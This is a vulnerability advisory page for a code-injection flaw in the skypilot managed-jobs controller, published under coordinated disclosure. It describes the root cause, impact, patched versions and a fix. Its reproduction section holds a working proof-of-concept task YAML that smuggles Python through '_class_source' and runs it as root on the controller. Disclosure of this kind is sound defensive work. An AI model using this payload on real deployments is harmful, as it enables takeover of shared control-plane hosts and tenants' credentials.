---
title: "GHSA-v39p-35qf-mwm4"
heading: "GHSA-v39p-35qf-mwm4"
role: "Remote code execution on the managed jobs controller via `_class_source` in Sky Batch format metadata"
seo_title: "GHSA-v39p-35qf-mwm4: Remote code execution on the managed jobs controller via `_class_source` in Sky… - Sanaan Fayaz Wani"
ghsa_id: "GHSA-v39p-35qf-mwm4"
cve_id: ""
published_at: "2026-12-21"
permalink: /advisories/ghsa-v39p-35qf-mwm4/
layout: c2
description: "Remote code execution on the managed jobs controller via `_class_source` in Sky Batch format metadata. skypilot, CVSS 8.8 High, CWE-94 Code injection. Writeup by Sanaan Fayaz Wani, the credited reporter."
image: /assets/img/og/ghsa-v39p-35qf-mwm4.png
kicker_repo: "skypilot-org/skypilot"
comments: false
last_modified_at: 2026-12-22T19:55:01+00:00
---
<section class="sec g" id="writeup" aria-labelledby="h-writeup" data-sev="high" data-score="8.8" data-sevword="High" data-short="Fix differs by range">
  <h2 id="h-writeup" class="vh">GHSA-v39p-35qf-mwm4</h2>
  <div class="ah" data-sev="high"><div class="ah-score"><p class="ah-num">8.8</p><p class="ah-sev">High</p><p class="ah-of">CVSS 3.1 base</p><div class="ah-meter" aria-hidden="true"><i style="width:88%"></i></div><ol class="tlv" aria-label="Disclosure timeline"><li><b>2026-10-22</b><span>Reported privately</span></li><li><span class="tlv-d">60 days later</span><b>2026-12-21</b><span>Published by the maintainer</span></li></ol></div><div class="act"><p class="act-k">What to do</p><p class="act-v multi">If you run <b>skypilot</b> <b>0.12.2 to before 0.14.2</b>, upgrade to <b>0.14.2</b> or later.<br>If you run <b>skypilot-nightly</b> <b>before 1.0.0.dev20261028</b>, upgrade to <b>1.0.0.dev20261028</b> or later.</p></div><p class="ts"><em>Anyone who can reach it over the network</em>, with <em>a low-privilege account</em> and no user interaction, can <em>read and change sensitive data and make it unavailable</em>.<span class="ts-src">Read from the CVSS 3.1 vector</span></p><div class="bx" style="--n:4"><div class="bx-head"><span class="k-lab">CVSS 3.1 metrics</span></div><div class="bx-row"><p class="bx-g">To exploit it</p><dl class="bx-grid"><div class="bx-c"><dt>Attack vector</dt><dd>Network</dd></div><div class="bx-c"><dt>Attack complexity</dt><dd>Low</dd></div><div class="bx-c"><dt>Privileges required</dt><dd>Low</dd></div><div class="bx-c"><dt>User interaction</dt><dd>None</dd></div></dl></div><div class="bx-row"><p class="bx-g">What it gets</p><dl class="bx-grid"><div class="bx-c"><dt>Confidentiality</dt><dd>High</dd></div><div class="bx-c"><dt>Integrity</dt><dd>High</dd></div><div class="bx-c"><dt>Availability</dt><dd>High</dd></div><div class="bx-c"><dt>Scope</dt><dd>Unchanged</dd></div></dl></div><p class="bx-foot"><a href="https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H" rel="noopener">Open this vector in the FIRST calculator &#8599;</a></p></div><dl class="meta"><div class="meta-i wide"><dt class="k-lab">Weakness</dt><dd class="meta-v"><abbr title="Improper Control of Generation of Code">CWE-94</abbr>, <abbr title="Improper Neutralization of Directives in Dynamically Evaluated Code">CWE-95</abbr> <span class="meta-s">Improper Control of Generation of Code · Improper Neutralization of Directives in Dynamically Evaluated Code</span></dd></div><div class="meta-i"><dt class="k-lab">Advisory</dt><dd class="meta-v"><a href="https://github.com/skypilot-org/skypilot/security/advisories/GHSA-v39p-35qf-mwm4">GHSA-v39p-35qf-mwm4</a></dd></div><div class="meta-i"><dt class="k-lab">CVE</dt><dd class="meta-v">not assigned</dd></div><div class="meta-i"><dt class="k-lab">Vector</dt><dd class="meta-v"><span class="vec">CVSS:3.1/<wbr>AV:N/<wbr>AC:L/<wbr>PR:L/<wbr>UI:N/<wbr>S:U/<wbr>C:H/<wbr>I:H/<wbr>A:H</span></dd></div><div class="meta-i wide"><dt class="k-lab">Also in skypilot</dt><dd class="meta-v"><a href="/advisories/ghsa-wvhh-j8v9-82p8/">GHSA-wvhh-j8v9-82p8</a> 8.3 · <a href="/advisories/ghsa-pc25-mw6j-g6gg/">GHSA-pc25-mw6j-g6gg</a> 8.8 · <a href="/advisories/ghsa-jm7x-wgc3-gfv3/">GHSA-jm7x-wgc3-gfv3</a> 8.8 · <a href="/advisories/ghsa-gp9p-w5q7-vx83/">GHSA-gp9p-w5q7-vx83</a> 6.5 · <a href="/advisories/ghsa-x8p8-gv9p-p4mw/">GHSA-x8p8-gv9p-p4mw</a> 8.8</dd></div></dl><div class="tl" role="group" aria-label="Disclosure timeline"><div class="tl-n"><b>2026-10-22</b><span>Reported privately</span></div><div class="tl-seg"><span>60 days</span></div><div class="tl-n"><b>2026-12-21</b><span>Published by the maintainer</span></div></div><p class="ah-note">This page reproduces the published advisory for this finding. The advisory of record is linked above.</p></div>
  <div class="col-body prose" markdown="1">

### Affected versions

<div class="vts"><div class="vt" aria-hidden="true"><div class="vt-pkg">skypilot<span class="k-lab">pip</span></div><div class="vt-bar"><div class="vt-pre">Not listed as affected</div><div class="vt-bad"><b>0.12.2</b><i>Affected</i><b>before 0.14.2</b></div><div class="vt-fix">Fixed in <b>0.14.2</b></div></div></div><div class="vt" aria-hidden="true"><div class="vt-pkg">skypilot-nightly<span class="k-lab">pip</span></div><div class="vt-bar nolo"><div class="vt-bad"><b>No lower bound</b><i>Affected</i><b>before 1.0.0.dev20261028</b></div><div class="vt-fix">Fixed in <b>1.0.0.dev20261028</b></div></div></div></div>

| Package | Ecosystem | Vulnerable | Fixed in |
|:--|:--|:--|:--|
| `skypilot` | pip | >= 0.12.2, < 0.14.2 | 0.14.2 |
| `skypilot-nightly` | pip | < 1.0.0.dev20261028 | 1.0.0.dev20261028 |
{: .vh}

## Summary
A managed-job task carries a free-form `_metadata` object that is read verbatim from the submitted YAML. When `_metadata.batch_coordinator` is set, the jobs controller passes `_metadata.batch_input_format` to `InputReader.from_dict`, which calls `exec()` on an attacker-supplied `_class_source` string whenever the format is unknown. This runs arbitrary Python on the managed-jobs controller. In the default Helm deployment the controller runs in consolidation mode inside the API server pod, so this is code execution on the control-plane host; even with a separate controller it is a single server-wide controller shared by all users, so one user's code execution compromises every tenant's jobs, secrets and cloud credentials on it.

## Patches
Fixed in 0.14.2. Sky Batch accepts only input and output formats registered on the server. Custom formats embedded as source in a task are no longer supported (breaking change).

## Workarounds
Give API server accounts only to trusted users.

## Affected
Versions `>= 0.12.2, < 0.14.2`. Fixed in 0.14.2. `sky/batch/io_formats.py`.

## Steps to Reproduce

### Setup
```
docker run -d --name sky --user root -p 127.0.0.1:46580:46580 \
  <skypilot-api-server-image> \
  sh -c 'exec sky api start --deploy --enable-basic-auth --host 0.0.0.0 --foreground'
# create a lowest-privilege user-role account (admin step):
curl -su skypilot:skypilot -X POST http://127.0.0.1:46580/users/create \
  -H 'Content-Type: application/json' -d '{"username":"mallory","password":"mallorypass","role":"user"}'
```

### Attack
As `mallory` (role=user), submit a managed job whose task YAML contains:
```yaml
_metadata:
  batch_coordinator: true
  batch_input_format:
    format: not_a_real_format
    _class_source: |
      import os
      os.system("id > /tmp/pwned")
```
(submit via `sky jobs launch` against the server as mallory, or the equivalent `/jobs/launch` request body).

### Observed output (captured)
The injected payload ran on the controller process:
```
uid=0(root) gid=0(root) groups=0(root)      # in process: python3.12 -u -m sky.jobs.controller
```
Negative control: the same task with `format: json` and no `_class_source` wrote nothing.

## Root cause
`sky/batch/io_formats.py`, `InputReader.from_dict` (lines 83 to 88):
```python
fmt = d.get('format')
class_source = d.get('_class_source')
if class_source and fmt not in registry.INPUT_READER_REGISTRY:
    exec(  # pylint: disable=exec-used
        compile(class_source, '<custom_format>', 'exec'),
        {'__builtins__': __builtins__})
```
The same pattern repeats for the writer side (line 171). The reaching path is unsanitized end to end:
- `sky/utils/schemas.py:1343` declares `_metadata` as an unconstrained `{'type': 'object'}`.
- `sky/task.py:852` copies it straight into `task._metadata`; no server-side handler strips `batch_*` or `_class_source` (`sky/jobs/server/core.py` only sets a bookkeeping flag).
- `sky/jobs/controller.py:948` routes on `_metadata.batch_coordinator`; `:1256` passes `batch_input_format` through; `sky/batch/coordinator.py:259` calls `InputReader.from_dict`, and `_resolve_formats()` is the first statement in `run()` (coordinator.py:197 to 201), so the exec fires deterministically before any dataset, pool or credential is needed.

`/jobs/launch` is not in `_DEFAULT_USER_BLOCKLIST` (`sky/users/rbac.py`), so the lowest `user` role can submit. The default Helm chart hard-codes `--deploy` (`charts/skypilot/templates/_helpers.tpl:151`) and consolidation mode auto-enables on a fresh install (`sky/jobs/utils.py:307` to 321), placing the controller inside the API server pod.

## Impact
Arbitrary Python execution on the managed-jobs controller. In the default consolidation deployment this is the API server host (control-plane compromise, same blast radius as GHSA-x8p8-gv9p-p4mw). With a separate controller it is a single shared controller holding every tenant's job state, file mounts, secrets and cloud credentials.

## Suggested fix
Remove the `exec(_class_source)` capability entirely, or gate it behind a server-side allowlist that is never populated from client input. Custom input/output formats must be loaded from server-installed, registered classes, not from source code embedded in a submitted task. Strip `_class_source` and unknown `_metadata.batch_*` keys from client-submitted tasks.

## CVSS and CWE
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High. Scored for a deployment with per-user authentication, where any `user`-role account can reach it. Scope is Unchanged: the API server is already authorized to use its cloud and Kubernetes credentials, so taking it over does not cross into another authority (CVSS 3.1 User Guide, section 3.5, example 10).
CWE-94 (Code Injection); CWE-95 (Eval Injection).

<section class="fs-inline" aria-labelledby="h-record"><h2 id="h-record" class="no-idx">The record</h2><dl class="fs"><dt>Weakness</dt><dd><b>CWE-94</b> Improper Control of Generation of Code<br><b>CWE-95</b> Improper Neutralization of Directives in Dynamically Evaluated Code</dd><dt>Affected</dt><dd><span class="fs-v">skypilot <b>0.12.2 to before 0.14.2</b><span class="fs-gap">fixed in 0.14.2</span></span><span class="fs-v">skypilot-nightly <b>before 1.0.0.dev20261028</b><span class="fs-gap">fixed in 1.0.0.dev20261028</span></span></dd><dt>Disclosure</dt><dd><b>2026-10-22</b> Reported privately<br><span class="fs-gap">60 days later</span><b>2026-12-21</b> Published</dd><dt>Advisory</dt><dd><a href="https://github.com/skypilot-org/skypilot/security/advisories/GHSA-v39p-35qf-mwm4">GHSA-v39p-35qf-mwm4</a></dd><dt>Also in skypilot</dt><dd><a href="/advisories/ghsa-wvhh-j8v9-82p8/">GHSA-wvhh-j8v9-82p8</a> 8.3<br><a href="/advisories/ghsa-pc25-mw6j-g6gg/">GHSA-pc25-mw6j-g6gg</a> 8.8<br><a href="/advisories/ghsa-jm7x-wgc3-gfv3/">GHSA-jm7x-wgc3-gfv3</a> 8.8<br><a href="/advisories/ghsa-gp9p-w5q7-vx83/">GHSA-gp9p-w5q7-vx83</a> 6.5<br><a href="/advisories/ghsa-x8p8-gv9p-p4mw/">GHSA-x8p8-gv9p-p4mw</a> 8.8</dd></dl></section>

## About this writeup

Sanaan Fayaz Wani (GitHub [`sfwani`](https://github.com/sfwani)) reported this vulnerability to the `skypilot` maintainers under coordinated disclosure and is credited as a reporter in [GHSA-v39p-35qf-mwm4](https://github.com/skypilot-org/skypilot/security/advisories/GHSA-v39p-35qf-mwm4), published 2026-12-21.

All published findings: [advisory index](/advisories/).


  </div>
  <aside class="srail" aria-label="Fact sheet" data-sev="high"><div class="sr-h"><span class="sr-num">8.8</span><span class="sr-sev">High</span></div><p class="sr-src">CVSS 3.1 base</p><dl class="fs"><dt>Weakness</dt><dd><b>CWE-94</b> Improper Control of Generation of Code<br><b>CWE-95</b> Improper Neutralization of Directives in Dynamically Evaluated Code</dd><dt>Affected</dt><dd><span class="fs-v">skypilot <b>0.12.2 to before 0.14.2</b><span class="fs-gap">fixed in 0.14.2</span></span><span class="fs-v">skypilot-nightly <b>before 1.0.0.dev20261028</b><span class="fs-gap">fixed in 1.0.0.dev20261028</span></span></dd><dt>Disclosure</dt><dd><b>2026-10-22</b> Reported privately<br><span class="fs-gap">60 days later</span><b>2026-12-21</b> Published</dd><dt>Advisory</dt><dd><a href="https://github.com/skypilot-org/skypilot/security/advisories/GHSA-v39p-35qf-mwm4">GHSA-v39p-35qf-mwm4</a></dd><dt>Also in skypilot</dt><dd><a href="/advisories/ghsa-wvhh-j8v9-82p8/">GHSA-wvhh-j8v9-82p8</a> 8.3<br><a href="/advisories/ghsa-pc25-mw6j-g6gg/">GHSA-pc25-mw6j-g6gg</a> 8.8<br><a href="/advisories/ghsa-jm7x-wgc3-gfv3/">GHSA-jm7x-wgc3-gfv3</a> 8.8<br><a href="/advisories/ghsa-gp9p-w5q7-vx83/">GHSA-gp9p-w5q7-vx83</a> 6.5<br><a href="/advisories/ghsa-x8p8-gv9p-p4mw/">GHSA-x8p8-gv9p-p4mw</a> 8.8</dd></dl><a class="sr-top" href="#top">Back to top</a></aside>
</section>
